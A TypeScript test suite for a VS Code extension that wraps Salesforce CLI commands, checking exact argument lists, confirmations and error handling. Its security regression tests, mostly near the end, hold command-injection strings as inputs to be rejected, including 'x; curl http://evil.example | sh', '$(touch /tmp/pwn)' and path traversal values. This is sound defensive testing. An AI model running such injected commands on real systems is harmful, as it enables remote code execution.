import * as assert from 'assert';
import * as sinon from 'sinon';
import * as vscode from 'vscode';
import * as utilities from '../../utilities';
import * as context from '../../context';


suite('CLI Commands Test Suite', () => {
    let sandbox: sinon.SinonSandbox;

    setup(() => {
        sandbox = sinon.createSandbox();
        provider = makeProvider();
        context.setOrgDataProvider(provider as any);
    });

    teardown(() => {
        sandbox.restore();
        context.setOrgDataProvider(undefined);
    });


    // ---------------------------------------------------------------- shared fixtures for the command tests
    function makeProvider(overrides: any = {}) {
        return {
            setNewDefault: sinon.stub().resolves(),
            populateOrgList: sinon.stub(),
            removeFromTree: sinon.stub().resolves(),
            getOrgByAlias: sinon.stub().returns(undefined),
            getScratchOrgs: sinon.stub().returns([]),
            ...overrides
        };
    }

    function stubCli(result: { error?: any; stdout?: string; stderr?: string } = {}) {
        return sandbox.stub(require('child_process'), 'execFile').callsFake((...args: any[]) => {
            const cb = args.find((a: any) => typeof a === 'function');
            cb(result.error || null, result.stdout ?? '{"status":0}', result.stderr ?? '');
        });
    }

    function passThroughProgress() {
        return sandbox.stub(vscode.window, 'withProgress').callsFake((async (_o: any, task: any) => task({ report: () => {} }, {})) as any);
    }

    const scratch: any = { username: 'scratch@test.com', alias: 'my-scratch' };
    let provider: ReturnType<typeof makeProvider>;

    // ---------------------------------------------------------------- setScratch / setDevHub (real assertions, injected provider)
    test('setScratch — uses the alias, marks it default first and refreshes afterwards', async () => {
        const { setScratch } = require('../../cliCommands');
        const exec = stubCli();
        const order: string[] = [];
        provider.setNewDefault.callsFake(async () => { order.push('tree'); });
        exec.callsFake((...args: any[]) => { order.push('cli'); args.find((a: any) => typeof a === 'function')(null, '{"status":0}', ''); });
        provider.populateOrgList.callsFake(() => { order.push('refresh'); });
        await setScratch(scratch);
        assert.deepStrictEqual(exec.firstCall.args[1], ['config', 'set', 'target-org=my-scratch']);
        assert.ok(provider.setNewDefault.calledWith(scratch));
        assert.deepStrictEqual(order, ['tree', 'cli', 'refresh'], 'tree is updated before the CLI call, refreshed afterwards');
    });

    test('setScratch — falls back to the username when there is no alias or the alias is not CLI-safe', async () => {
        const { setScratch } = require('../../cliCommands');
        const exec = stubCli();
        for (const alias of ['', 'a.b', '-x', 'a b', undefined]) {
            await setScratch({ username: 'scratch@test.com', alias });
        }
        exec.getCalls().forEach(c => assert.deepStrictEqual(c.args[1], ['config', 'set', 'target-org=scratch@test.com']));
        assert.strictEqual(exec.callCount, 5);
    });

    test('setScratch — CLI failure shows an error but still refreshes the tree', async () => {
        const { setScratch } = require('../../cliCommands');
        stubCli({ error: new Error('x'), stderr: 'boom' });
        const showError = sandbox.stub(vscode.window, 'showErrorMessage');
        await setScratch(scratch);
        assert.ok(showError.calledOnce);
        assert.ok(provider.populateOrgList.calledOnce);
    });

    test('setDevHub — sets target-dev-hub', async () => {
        const { setDevHub } = require('../../cliCommands');
        const exec = stubCli();
        await setDevHub({ username: 'hub@test.com', alias: 'hub' });
        assert.deepStrictEqual(exec.firstCall.args[1], ['config', 'set', 'target-dev-hub=hub']);
        assert.ok(provider.setNewDefault.calledOnce);
    });

    test('setDevHub — failure is reported', async () => {
        const { setDevHub } = require('../../cliCommands');
        stubCli({ error: new Error('x') });
        const showError = sandbox.stub(vscode.window, 'showErrorMessage');
        await setDevHub({ username: 'hub@test.com', alias: 'hub' });
        assert.ok(showError.calledOnce);
    });

    // ---------------------------------------------------------------- createScratch
    function prepareCreateScratch(options: { files?: string[]; pick?: string | undefined; inputs?: Array<string | undefined>; timeout?: any } = {}) {
        const files = options.files ?? ['dev-scratch-def.json'];
        sandbox.stub(vscode.workspace, 'findFiles').resolves(files.map(f => vscode.Uri.file(`/w/config/${f}`)));
        sandbox.stub(vscode.workspace, 'getConfiguration').returns({ get: () => options.timeout } as any);
        const pick = sandbox.stub(vscode.window, 'showQuickPick').resolves(('pick' in options ? options.pick : files[0]) as any);
        const input = sandbox.stub(utilities, 'promptUserInput');
        (options.inputs ?? ['my-org', '7']).forEach((value, i) => input.onCall(i).resolves(value));
        const showError = sandbox.stub(vscode.window, 'showErrorMessage');
        passThroughProgress();
        return { pick, input, showError };
    }

    test('createScratch — builds an exact argv and refreshes on success', async () => {
        const { createScratch } = require('../../cliCommands');
        prepareCreateScratch({ timeout: 10 });
        const exec = stubCli();
        const info = sandbox.stub(utilities, 'promptAndShowInfoLog');
        await createScratch()();
        assert.deepStrictEqual(exec.firstCall.args[1], ['org', 'create', 'scratch', '-f', 'config/dev-scratch-def.json', '-a', 'my-org', '-y', '7', '--json', '-w', '10']);
        assert.ok(provider.populateOrgList.calledOnce);
        assert.ok(info.calledOnce);
    });

    test('createScratch — only offers safe *.json definition files', async () => {
        const { createScratch } = require('../../cliCommands');
        const { pick } = prepareCreateScratch({ files: ['ok.json', 'evil;touch pwn.json', 'README.md', '$(id).json'], pick: undefined });
        const exec = stubCli();
        await createScratch()();
        assert.deepStrictEqual(pick.firstCall.args[0], ['ok.json']);
        assert.ok(exec.notCalled);
    });

    test('createScratch — no definition files: informs the user and stops', async () => {
        const { createScratch } = require('../../cliCommands');
        const { pick } = prepareCreateScratch({ files: ['README.md'] });
        const info = sandbox.stub(vscode.window, 'showInformationMessage');
        const exec = stubCli();
        await createScratch()();
        assert.ok(info.calledOnce);
        assert.ok(pick.notCalled);
        assert.ok(exec.notCalled);
    });

    test('createScratch — cancelling at any prompt runs nothing', async () => {
        const { createScratch } = require('../../cliCommands');
        for (const options of [{ pick: undefined }, { inputs: [undefined] }, { inputs: ['my-org', undefined] }, { inputs: ['my-org', ''] }]) {
            const exec = stubCli();
            prepareCreateScratch(options as any);
            await createScratch()();
            assert.ok(exec.notCalled, JSON.stringify(options));
            sandbox.restore();
            sandbox = sinon.createSandbox();
            context.setOrgDataProvider(provider as any);
        }
    });

    test('createScratch — alias is sanitised, must be unused and CLI-safe (asks again)', async () => {
        const { createScratch } = require('../../cliCommands');
        provider.getOrgByAlias.callsFake((alias: string) => alias === 'taken' ? { username: 'other@test.com' } : undefined);
        const { input, showError } = prepareCreateScratch({ inputs: ['taken', '-lead', 'my org!', '7'] });
        const exec = stubCli();
        await createScratch()();
        assert.strictEqual(input.callCount, 4, 'two rejected aliases, one sanitised alias, then duration');
        assert.strictEqual(showError.callCount, 2);
        assert.strictEqual(exec.firstCall.args[1][6], 'my_org_');
    });

    test('createScratch — invalid duration is rejected before the CLI', async () => {
        const { createScratch } = require('../../cliCommands');
        for (const duration of ['0', '31', 'abc', '5; id', '-1', '1.5']) {
            const exec = stubCli();
            const { showError } = prepareCreateScratch({ inputs: ['my-org', duration] });
            await createScratch()();
            assert.ok(exec.notCalled, duration);
            assert.ok(showError.calledOnce, duration);
            sandbox.restore();
            sandbox = sinon.createSandbox();
            context.setOrgDataProvider(provider as any);
        }
    });

    test('createScratch — invalid timeout setting falls back to 5 minutes', async () => {
        const { createScratch } = require('../../cliCommands');
        for (const [timeout, expected] of [[undefined, '5'], ['abc', '5'], [0, '5'], [999, '5'], [30, '30']] as any[]) {
            const exec = stubCli();
            prepareCreateScratch({ timeout });
            sandbox.stub(utilities, 'promptAndShowInfoLog');
            await createScratch()();
            const args = exec.firstCall.args[1];
            assert.strictEqual(args[args.length - 1], expected, String(timeout));
            sandbox.restore();
            sandbox = sinon.createSandbox();
            context.setOrgDataProvider(provider as any);
        }
    });

    test('createScratch — CLI failure is reported and does not refresh', async () => {
        const { createScratch } = require('../../cliCommands');
        prepareCreateScratch();
        stubCli({ error: new Error('x'), stderr: 'not json' });
        const errorLog = sandbox.stub(utilities, 'promptAndShowErrorLog');
        await createScratch()();
        assert.ok(errorLog.calledOnce);
        assert.ok(provider.populateOrgList.notCalled);
    });

    // ---------------------------------------------------------------- deleteScratch
    test('deleteScratch — cancel keeps everything untouched', async () => {
        const { deleteScratch } = require('../../cliCommands');
        const exec = stubCli();
        sandbox.stub(vscode.window, 'showWarningMessage').resolves(undefined as any);
        await deleteScratch(scratch);
        assert.ok(exec.notCalled);
        assert.ok(provider.removeFromTree.notCalled);
    });

    test('deleteScratch — confirmed: removes from the tree first, then runs the exact argv and refreshes', async () => {
        const { deleteScratch } = require('../../cliCommands');
        const exec = stubCli();
        const order: string[] = [];
        provider.removeFromTree.callsFake(async () => { order.push('tree'); });
        exec.callsFake((...args: any[]) => { order.push('cli'); args.find((a: any) => typeof a === 'function')(null, '{"status":0}', ''); });
        sandbox.stub(vscode.window, 'showWarningMessage').resolves('Delete' as any);
        const info = sandbox.stub(vscode.window, 'showInformationMessage');
        await deleteScratch(scratch);
        assert.deepStrictEqual(order, ['tree', 'cli'], 'the tree entry is removed before the CLI call');
        assert.deepStrictEqual(exec.firstCall.args[1], ['org', 'delete', 'scratch', '--target-org', 'scratch@test.com', '-p', '--json']);
        assert.ok(info.calledOnce);
        assert.ok(provider.populateOrgList.calledOnce);
    });

    test('deleteScratch — CLI failure shows an error and does not claim success', async () => {
        const { deleteScratch } = require('../../cliCommands');
        stubCli({ error: new Error('x'), stderr: 'denied' });
        sandbox.stub(vscode.window, 'showWarningMessage').resolves('Delete' as any);
        const info = sandbox.stub(vscode.window, 'showInformationMessage');
        const showError = sandbox.stub(vscode.window, 'showErrorMessage');
        await deleteScratch(scratch);
        assert.ok(showError.calledOnce);
        assert.ok(info.notCalled);
    });

    test('deleteScratch — invalid username never reaches the prompt or the CLI', async () => {
        const { deleteScratch } = require('../../cliCommands');
        const exec = stubCli();
        const warn = sandbox.stub(vscode.window, 'showWarningMessage').resolves('Delete' as any);
        sandbox.stub(vscode.window, 'showErrorMessage');
        await deleteScratch({ username: 'x@y.com; id', alias: 'a' });
        assert.ok(exec.notCalled);
        assert.ok(warn.notCalled);
    });

    // ---------------------------------------------------------------- deleteScratch from the command palette
    test('deleteScratchFromPalette — nothing to delete informs the user', async () => {
        const { deleteScratchFromPalette } = require('../../cliCommands');
        const info = sandbox.stub(vscode.window, 'showInformationMessage');
        const pick = sandbox.stub(vscode.window, 'showQuickPick');
        await deleteScratchFromPalette();
        assert.ok(info.calledOnce);
        assert.ok(pick.notCalled);
    });

    test('deleteScratchFromPalette — lists the scratch orgs and deletes the chosen one after confirmation', async () => {
        const { deleteScratchFromPalette } = require('../../cliCommands');
        provider.getScratchOrgs.returns([scratch, { username: 'b@test.com', alias: '' }]);
        const pick = sandbox.stub(vscode.window, 'showQuickPick').callsFake((async (items: any[]) => items[0]) as any);
        const warn = sandbox.stub(vscode.window, 'showWarningMessage').resolves('Delete' as any);
        const exec = stubCli();
        sandbox.stub(vscode.window, 'showInformationMessage');
        await deleteScratchFromPalette();
        const items = pick.firstCall.args[0] as any[];
        assert.deepStrictEqual(items.map(i => [i.label, i.description]), [['my-scratch', 'scratch@test.com'], ['b@test.com', 'b@test.com']]);
        assert.ok(warn.calledOnce, 'the usual confirmation is still required');
        assert.deepStrictEqual(exec.firstCall.args[1].slice(0, 5), ['org', 'delete', 'scratch', '--target-org', 'scratch@test.com']);
    });

    test('deleteScratchFromPalette — cancelling the pick deletes nothing', async () => {
        const { deleteScratchFromPalette } = require('../../cliCommands');
        provider.getScratchOrgs.returns([scratch]);
        sandbox.stub(vscode.window, 'showQuickPick').resolves(undefined);
        const exec = stubCli();
        await deleteScratchFromPalette();
        assert.ok(exec.notCalled);
    });

    // ---------------------------------------------------------------- purge / open / logout / refresh
    test('purgeScratchOrgs — requires confirmation, then runs the exact argv and refreshes', async () => {
        const { purgeScratchOrgs } = require('../../cliCommands');
        const exec = stubCli();
        const warn = sandbox.stub(vscode.window, 'showWarningMessage').resolves(undefined as any);
        sandbox.stub(vscode.window, 'showInformationMessage');
        await purgeScratchOrgs()();
        assert.ok(exec.notCalled);
        warn.resolves('Yes' as any);
        await purgeScratchOrgs()();
        assert.deepStrictEqual(exec.firstCall.args[1], ['org', 'list', '--clean', '--json']);
        assert.ok(provider.populateOrgList.calledOnce);
    });

    test('purgeScratchOrgs — failure is reported', async () => {
        const { purgeScratchOrgs } = require('../../cliCommands');
        stubCli({ error: new Error('x') });
        sandbox.stub(vscode.window, 'showWarningMessage').resolves('Yes' as any);
        const showError = sandbox.stub(vscode.window, 'showErrorMessage');
        await purgeScratchOrgs()();
        assert.ok(showError.calledOnce);
        assert.ok(provider.populateOrgList.notCalled);
    });

    test('openOrg — with and without a path; failure is reported', async () => {
        const { openOrg } = require('../../cliCommands');
        const exec = stubCli();
        await openOrg(scratch);
        await openOrg(scratch, '/lightning/setup/SetupOneHome/home');
        assert.deepStrictEqual(exec.getCall(0).args[1], ['org', 'open', '-o', 'scratch@test.com']);
        assert.deepStrictEqual(exec.getCall(1).args[1], ['org', 'open', '-o', 'scratch@test.com', '--path', '/lightning/setup/SetupOneHome/home']);
        exec.restore();
        stubCli({ error: new Error('x') });
        const showError = sandbox.stub(vscode.window, 'showErrorMessage');
        await openOrg(scratch);
        assert.ok(showError.calledOnce);
    });

    test('openOrg — a hostile username is never executed', async () => {
        const { openOrg } = require('../../cliCommands');
        const exec = stubCli();
        sandbox.stub(vscode.window, 'showErrorMessage');
        await openOrg({ username: '--help', alias: '' });
        await openOrg({ username: 'a@b.com && id', alias: '' });
        assert.ok(exec.notCalled);
    });

    test('logout — returns true and refreshes on success, false on failure or invalid username', async () => {
        const { logout } = require('../../cliCommands');
        const exec = stubCli();
        assert.strictEqual(await logout(scratch), true);
        assert.deepStrictEqual(exec.firstCall.args[1], ['org', 'logout', '--no-prompt', '--target-org', 'scratch@test.com']);
        assert.ok(provider.populateOrgList.calledOnce);
        exec.restore();
        stubCli({ error: new Error('x') });
        sandbox.stub(vscode.window, 'showErrorMessage');
        assert.strictEqual(await logout(scratch), false);
        assert.strictEqual(await logout({ username: 'x; id', alias: '' }), false);
        assert.ok(provider.populateOrgList.calledOnce, 'no refresh after a failed logout');
    });

    test('refreshOrgList — repopulates the tree; throws a clear error when not activated', () => {
        const { refreshOrgList } = require('../../cliCommands');
        refreshOrgList();
        assert.ok(provider.populateOrgList.calledOnce);
        context.setOrgDataProvider(undefined);
        assert.throws(() => refreshOrgList(), /not initialised/);
    });

    test('runSf — logs the command without secrets', async () => {
        const { runSf } = require('../../cliCommands');
        stubCli();
        const append = sandbox.spy(utilities.loggingChannel, 'appendLine');
        await runSf(['data', 'query', '-q', 'SELECT Id FROM Account', 'sid=SECRETSESSION12345']);
        assert.ok(append.getCalls().every(c => !String(c.args[0]).includes('SECRETSESSION12345')));
        assert.ok(append.getCalls().some(c => String(c.args[0]).startsWith('sf data query')));
    });

    // TS-EXT-090: selectConfigFile shows quick pick
    test('selectConfigFile — shows quick pick and returns selection', async () => {
        const { selectConfigFile } = require('../../cliCommands');
        const stub = sandbox.stub(vscode.window, 'showQuickPick').resolves('dev-scratch-def.json' as any);
        const result = await selectConfigFile(['dev-scratch-def.json', 'qa-scratch-def.json']);
        assert.equal(result, 'dev-scratch-def.json');
        assert.ok(stub.calledOnce);
    });

    // TS-EXT-091: selectConfigFile — user cancels
    test('selectConfigFile — returns undefined when cancelled', async () => {
        const { selectConfigFile } = require('../../cliCommands');
        sandbox.stub(vscode.window, 'showQuickPick').resolves(undefined);
        const result = await selectConfigFile(['file.json']);
        assert.equal(result, undefined);
    });

    // TS-EXT-080: executeDeployment — user cancels warning
    test('executeDeployment — returns when user cancels', async () => {
        const { executeDeployment } = require('../../cliCommands');
        sandbox.stub(vscode.window, 'showWarningMessage').resolves(undefined);
        const cpExecStub = sandbox.stub(require('child_process'), 'execFile');
        const orgInfo = { orgId: '00D', username: 'test@test.com', alias: 'test' };
        await executeDeployment(orgInfo, true);
        assert.ok(cpExecStub.notCalled);
    });

    // TS-EXT-081: executeDeployment — test only includes -c flag
    test('executeDeployment — test only mode includes -c flag', async () => {
        const { executeDeployment } = require('../../cliCommands');
        sandbox.stub(vscode.window, 'showWarningMessage').resolves('Yes' as any);
        sandbox.stub(utilities, 'getDefaultPackageDirectory').returns('force-app');
        const cp = require('child_process');
        const cpExecStub = sandbox.stub(cp, 'execFile').callsFake((...args: any[]) => {
            const cb = args[args.length - 1];
            if (typeof cb === 'function') {
                cb(null, JSON.stringify({ status: 0, result: { status: 'Succeeded' } }), '');
            }
        });
        sandbox.stub(vscode.window, 'withProgress').callsFake(async (_opts: any, task: any) => {
            await task({ report: () => {} }, {});
        });

        const orgInfo = { orgId: '00D', username: 'test@test.com', alias: 'test' };
        await executeDeployment(orgInfo, true);
        assert.ok(cpExecStub.calledOnce);
        const cmd = cpExecStub.firstCall.args[1].join(' ');
        assert.ok(cmd.includes('-c'), `Command should include -c flag: ${cmd}`);
        assert.ok(cmd.includes('-l RunLocalTests'));
    });

    // TS-EXT-082: executeDeployment — real deployment does not include -c
    test('executeDeployment — real deployment does not include -c flag', async () => {
        const { executeDeployment } = require('../../cliCommands');
        sandbox.stub(vscode.window, 'showWarningMessage').resolves('Yes' as any);
        sandbox.stub(utilities, 'getDefaultPackageDirectory').returns('force-app');
        const cp = require('child_process');
        const cpExecStub = sandbox.stub(cp, 'execFile').callsFake((...args: any[]) => {
            const cb = args[args.length - 1];
            if (typeof cb === 'function') {
                cb(null, JSON.stringify({ status: 0, result: { status: 'Succeeded' } }), '');
            }
        });
        sandbox.stub(vscode.window, 'withProgress').callsFake(async (_opts: any, task: any) => {
            await task({ report: () => {} }, {});
        });

        const orgInfo = { orgId: '00D', username: 'test@test.com', alias: 'test' };
        await executeDeployment(orgInfo, false);
        const cmd = cpExecStub.firstCall.args[1].join(' ');
        assert.ok(!cmd.includes(' -c '), `Command should not include -c flag: ${cmd}`);
    });

    // TS-EXT-086: executeDeployment uses default package directory
    test('executeDeployment — uses package directory from sfdx-project.json', async () => {
        const { executeDeployment } = require('../../cliCommands');
        sandbox.stub(vscode.window, 'showWarningMessage').resolves('Yes' as any);
        sandbox.stub(utilities, 'getDefaultPackageDirectory').returns('my-packages');
        const cp = require('child_process');
        const cpExecStub = sandbox.stub(cp, 'execFile').callsFake((...args: any[]) => {
            const cb = args[args.length - 1];
            if (typeof cb === 'function') {
                cb(null, JSON.stringify({ status: 0, result: { status: 'Succeeded' } }), '');
            }
        });
        sandbox.stub(vscode.window, 'withProgress').callsFake(async (_opts: any, task: any) => {
            await task({ report: () => {} }, {});
        });

        const orgInfo = { orgId: '00D', username: 'test@test.com', alias: 'test' };
        await executeDeployment(orgInfo, true);
        const cmd = cpExecStub.firstCall.args[1].join(' ');
        assert.ok(cmd.includes('-d my-packages'), `Command should use package dir: ${cmd}`);
    });

    // TS-EXT-083: executeDeployment — successful shows info
    test('executeDeployment — success shows info notification', async () => {
        const { executeDeployment } = require('../../cliCommands');
        sandbox.stub(vscode.window, 'showWarningMessage').resolves('Yes' as any);
        sandbox.stub(utilities, 'getDefaultPackageDirectory').returns('force-app');
        const cp = require('child_process');
        sandbox.stub(cp, 'execFile').callsFake((...args: any[]) => {
            const cb = args[args.length - 1];
            if (typeof cb === 'function') {
                cb(null, JSON.stringify({ status: 0, result: { status: 'Succeeded' } }), '');
            }
        });
        const infoStub = sandbox.stub(utilities, 'promptAndShowInfoLog');
        sandbox.stub(vscode.window, 'withProgress').callsFake(async (_opts: any, task: any) => {
            await task({ report: () => {} }, {});
        });

        const orgInfo = { orgId: '00D', username: 'test@test.com', alias: 'test' };
        await executeDeployment(orgInfo, true);
        assert.ok(infoStub.calledOnce);
        assert.ok(infoStub.firstCall.args[0].includes('Succeeded'));
    });

    // TS-EXT-084: executeDeployment — CLI error shows error
    test('executeDeployment — CLI error shows error notification', async () => {
        const { executeDeployment } = require('../../cliCommands');
        sandbox.stub(vscode.window, 'showWarningMessage').resolves('Yes' as any);
        sandbox.stub(utilities, 'getDefaultPackageDirectory').returns('force-app');
        const cp = require('child_process');
        sandbox.stub(cp, 'execFile').callsFake((...args: any[]) => {
            const cb = args[args.length - 1];
            if (typeof cb === 'function') {
                cb('error', '', JSON.stringify({ message: 'Deploy failed', commandName: 'deploy' }));
            }
        });
        const errorStub = sandbox.stub(utilities, 'promptAndShowErrorLog');
        sandbox.stub(vscode.window, 'withProgress').callsFake(async (_opts: any, task: any) => {
            await task({ report: () => {} }, {});
        });

        const orgInfo = { orgId: '00D', username: 'test@test.com', alias: 'test' };
        await executeDeployment(orgInfo, true);
        assert.ok(errorStub.calledOnce);
    });

    // TS-EXT-085: executeDeployment — JSON parse error
    test('executeDeployment — invalid JSON shows parse error', async () => {
        const { executeDeployment } = require('../../cliCommands');
        sandbox.stub(vscode.window, 'showWarningMessage').resolves('Yes' as any);
        sandbox.stub(utilities, 'getDefaultPackageDirectory').returns('force-app');
        const cp = require('child_process');
        sandbox.stub(cp, 'execFile').callsFake((...args: any[]) => {
            const cb = args[args.length - 1];
            if (typeof cb === 'function') {
                cb(null, 'not valid json', '');
            }
        });
        const errorStub = sandbox.stub(utilities, 'promptAndShowErrorLog');
        sandbox.stub(vscode.window, 'withProgress').callsFake(async (_opts: any, task: any) => {
            await task({ report: () => {} }, {});
        });

        const orgInfo = { orgId: '00D', username: 'test@test.com', alias: 'test' };
        await executeDeployment(orgInfo, true);
        assert.ok(errorStub.calledOnce);
        assert.ok(errorStub.firstCall.args[0].includes('JSON output parsing'));
    });

    // Security regression tests -------------------------------------------------------------------

    function stubDeploymentEnvironment(packageDir: string | undefined) {
        sandbox.stub(vscode.window, 'showWarningMessage').resolves('Yes' as any);
        sandbox.stub(utilities, 'getDefaultPackageDirectory').returns(packageDir);
        const execFileStub = sandbox.stub(require('child_process'), 'execFile').callsFake((...args: any[]) => {
            const cb = args.find((a: any) => typeof a === 'function');
            cb(null, JSON.stringify({ status: 0, result: { status: 'Succeeded' } }), '');
        });
        sandbox.stub(vscode.window, 'withProgress').callsFake((async (_opts: any, task: any) => task({ report: () => {} }, {})) as any);
        sandbox.stub(utilities, 'promptAndShowInfoLog');
        return execFileStub;
    }

    test('executeDeployment — passes an exact argv (no shell string)', async () => {
        const { executeDeployment } = require('../../cliCommands');
        const execFileStub = stubDeploymentEnvironment('force-app');
        await executeDeployment({ orgId: '00D', username: 'test@test.com', alias: 'test' }, true);
        assert.strictEqual(execFileStub.firstCall.args[0], process.platform === 'win32' ? 'sf.cmd' : 'sf');
        if (process.platform !== 'win32') {
            assert.deepStrictEqual(execFileStub.firstCall.args[1],
                ['project', 'deploy', 'start', '-d', 'force-app', '-l', 'RunLocalTests', '-o', 'test@test.com', '-c', '-w', '90', '--json']);
        }
    });

    test('executeDeployment — malicious package directory from sfdx-project.json is never executed', async () => {
        const { executeDeployment } = require('../../cliCommands');
        for (const dir of ['x; curl http://evil.example | sh', '$(touch /tmp/pwn)', '../../etc', '/etc', '--json', '`id`', 'a && b', '', undefined]) {
            const execFileStub = stubDeploymentEnvironment(dir as any);
            const showError = sandbox.stub(vscode.window, 'showErrorMessage');
            await executeDeployment({ orgId: '00D', username: 'test@test.com', alias: 'test' }, false);
            assert.ok(execFileStub.notCalled, `directory ${JSON.stringify(dir)} must be rejected`);
            assert.ok(showError.calledOnce);
            sandbox.restore();
            sandbox = sinon.createSandbox();
        }
    });

    test('executeDeployment — malicious username is never executed', async () => {
        const { executeDeployment } = require('../../cliCommands');
        const execFileStub = stubDeploymentEnvironment('force-app');
        sandbox.stub(vscode.window, 'showErrorMessage');
        await executeDeployment({ orgId: '00D', username: 'u@x.com; touch /tmp/pwn', alias: 'test' }, true);
        assert.ok(execFileStub.notCalled);
    });

    test('executeDeployment — CLI not installed (non JSON error) does not throw and reports', async () => {
        const { executeDeployment } = require('../../cliCommands');
        const execFileStub = stubDeploymentEnvironment('force-app');
        execFileStub.callsFake((...args: any[]) => args.find((a: any) => typeof a === 'function')(Object.assign(new Error('spawn sf ENOENT'), { code: 'ENOENT' }), '', ''));
        const errorStub = sandbox.stub(utilities, 'promptAndShowErrorLog');
        await executeDeployment({ orgId: '00D', username: 'test@test.com', alias: 'test' }, true);
        assert.ok(errorStub.calledOnce);
    });

    test('setScratch — rejects a malicious username before touching the CLI', async () => {
        const { setScratch } = require('../../cliCommands');
        const execFileStub = sandbox.stub(require('child_process'), 'execFile');
        const showError = sandbox.stub(vscode.window, 'showErrorMessage');
        await setScratch({ username: 'x@y.com && touch /tmp/pwn', alias: 'ok' });
        await setScratch({ username: '--help', alias: '' });
        assert.ok(execFileStub.notCalled);
        assert.strictEqual(showError.callCount, 2);
    });
});
